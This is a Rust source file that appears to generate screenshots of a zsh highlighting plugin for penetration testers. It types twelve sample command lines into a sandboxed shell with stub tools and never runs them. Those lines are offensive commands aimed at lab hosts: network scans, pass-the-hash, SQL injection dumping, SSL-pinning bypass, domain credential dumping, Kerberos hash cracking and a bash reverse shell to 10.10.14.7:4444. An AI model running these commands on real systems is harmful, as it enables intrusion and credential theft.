//! `nosh-lab lines FOLDER`: twelve lines of a working day, all in one
//! terminal, with each palette in dark and light; and the same lines beside
//! `zsh-syntax-highlighting`. Nothing runs: each line is typed and left with
//! Ctrl+C.

use nosh_lab::{Home, Look, Picture, Scene, Shell};
use std::io;
use std::path::Path;

const LINES: &[&str] = &[
    "sudo nmap -sC -sV -p 80,443,8443 10.10.11.0/24 --exclude $GATEWAY -oA web  # subred",
    "export LHOST=10.10.14.7 && nxc smb $TARGET -u svc_web -H aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c --shares",
    concat!(
        "ffuf -u https://portal.olmeca.htb:8443/api/v2/FUZZ?id=3 -w ~/SecLists/Discovery/Web-Content/raft-small-words.txt -H \"Authorization: Bearer ",
        "eyJhbGciOiJIUzI1NiJ9\" -fc 404 | tee api.txt"
    ),
    "curl -sk https://portal.olmeca.htb:8443/login -d 'user=admin&password=Otono#2026' -b 'PHPSESSID=8f14e45f' -x 127.0.0.1:8080",
    "sqlmap -u \"http://10.10.11.42/item.php?id=1*\" --batch --level 3 --dbms mysql -D app --dump",
    "adb shell am start -n com.olmeca.app/.MainActivity --es url https://portal.olmeca.htb",
    "frida -U -f com.olmeca.app -l scripts/ssl-bypass.js",
    "impacket-secretsdump olmeca.htb/fsmith:'Otono#2026'@10.10.11.42 -just-dc-ntlm > ntds.txt; ll loot/",
    "hashcat -m 13100 '$krb5tgs$23$*svc_web$OLMECA.HTB$http/portal*$63386d22d359' ~/SecLists/rockyou.txt -r best64.rule",
    "ssh -L 8080:127.0.0.1:80 fsmith@10.10.11.42 'sudo -l; grep root /etc/crontab'",
    "bash -c \"bash -i >& /dev/tcp/10.10.14.7/4444 0>&1\"",
    "gerp -r pass loot/; gobuster dir -u http://10.10.12.42/ -w /usr/share/wordlist/common.txt --treads 50 -o \"salida.txt",
];

/// They do nothing: only their names matter, and only if somebody ran them.
const TOOLS: &[&str] = &[
    "sudo",
    "nmap",
    "nxc",
    "ffuf",
    "curl",
    "sqlmap",
    "adb",
    "frida",
    "impacket-secretsdump",
    "hashcat",
    "ssh",
    "gobuster",
    "bash",
    "tee",
    "grep",
];

const FILES: &[&str] = &[
    "SecLists/Discovery/Web-Content/raft-small-words.txt",
    "SecLists/rockyou.txt",
    "best64.rule",
    "scripts/ssl-bypass.js",
    "ntds.txt",
    "loot/x",
];

const THEIRS: &str = "zmodload zsh/zle; bindkey -e\nfor f in /usr/share/zsh/plugins /usr/share; do f+=/zsh-syntax-highlighting/zsh-syntax-highlighting.zsh; [[ -r $f ]] && source $f && break; done\n";

pub fn take(folder: &str) -> io::Result<()> {
    let folder = Path::new(folder);
    let picture = Picture::new(30.0)?;
    let mut dark = Look::DARK;
    let mut light = Look::LIGHT;
    for (accent, name) in [("blue", "azul"), ("nosbar", "nosbar")] {
        if accent == "blue" {
            (dark.cursor, light.cursor) = (0x60a5fa, 0x2f6fe0);
        } else {
            (dark.cursor, light.cursor) = (Look::DARK.cursor, Look::LIGHT.cursor);
        }
        for (theme, spanish, look) in [("dark", "oscuro", dark), ("light", "claro", light)] {
            let screen = shot(Some(accent), theme, 102)?;
            let scene = Scene {
                screen: &screen,
                look,
            };
            picture.save(&[scene], &folder.join(format!("doce-{name}-{spanish}.png")))?;
        }
    }
    (dark.cursor, light.cursor) = (0x60a5fa, 0x2f6fe0);
    for (theme, spanish, look) in [("dark", "oscuro", dark), ("light", "claro", light)] {
        for (accent, side) in [(None, "antes"), (Some("blue"), "despues")] {
            let screen = shot(accent, theme, 76)?;
            let scene = Scene {
                screen: &screen,
                look,
            };
            picture.save(&[scene], &folder.join(format!("{side}-{spanish}.png")))?;
        }
        let screen = like_yours(theme)?;
        let scene = Scene {
            screen: &screen,
            look,
        };
        picture.save(&[scene], &folder.join(format!("con-lo-suyo-{spanish}.png")))?;
    }
    Ok(())
}

/// A shell with your files and plugins, and a line half typed: the rest is what
/// `zsh-autosuggestions` offers.
fn like_yours(theme: &str) -> io::Result<vt100::Screen> {
    let mut home = Home::like_yours()?;
    home.write(
        ".zsh_history",
        ": 1:0;nxc smb 10.10.11.42 -u svc_web -p 'Otono#2026' --shares\n",
    )?;
    home.append(".zshrc.local", "TARGET=10.10.11.42\n")?;
    home.tool("nxc", "")?;
    home.set("NOSH_THEME", theme).set("NOSH_ACCENT", "blue");
    let mut shell = Shell::sized(&home, 12, 90)?;
    for line in [
        "cat <<< \"10.10.11.42 portal.olmeca.htb\" ",
        "nxc smb 10.10.11.42 -u svc",
    ] {
        shell.type_text(line);
        shell.quiet(std::time::Duration::from_millis(400));
        if line.starts_with("cat") {
            shell.send(b"\x03");
            shell.settle();
        }
    }
    Ok(shell.screen().clone())
}

/// All the lines in one terminal, with nosh and an accent or without it.
fn shot(accent: Option<&str>, theme: &str, columns: u16) -> io::Result<vt100::Screen> {
    let mut home = Home::empty()?;
    let prompt = if theme == "dark" {
        "#60a5fa"
    } else {
        "#2563cf"
    };
    let plugin = if accent.is_some() {
        "source $NOSH_LAB_PLUGIN\n"
    } else {
        THEIRS
    };
    home.write(
        ".zshrc",
        &format!(
            "setopt interactive_comments\nPS1='%F{{{prompt}}}❯%f '\nalias ll='ls -la'\n\
             TARGET=10.10.11.42 LHOST=10.10.14.7 GATEWAY=10.10.11.1\n{plugin}"
        ),
    )?;
    for file in FILES {
        home.write(file, "")?;
    }
    for tool in TOOLS {
        home.tool(tool, "")?;
    }
    home.set("NOSH_THEME", theme);
    if let Some(accent) = accent {
        home.set("NOSH_ACCENT", accent);
        // Without an engagement no host is out of it.
        home.nosh(&["eng", "new", "olmeca"])?;
        home.nosh(&["target", "set", "10.10.11.42"])?;
        home.nosh(&["target", "add", "10.10.11.0/24"])?;
        home.nosh(&["target", "add", "olmeca.htb"])?;
        home.nosh(&["target", "add", "portal.olmeca.htb"])?;
    }
    let mut shell = Shell::sized(&home, 64, columns)?;
    for (number, line) in LINES.iter().enumerate() {
        shell.paste(line);
        // What was pasted stops being marked, and the last word is done.
        shell.send(b" ");
        shell.settle();
        if number + 1 < LINES.len() {
            shell.send(b"\x03");
            shell.settle();
        }
    }
    Ok(shell.screen().clone())
}
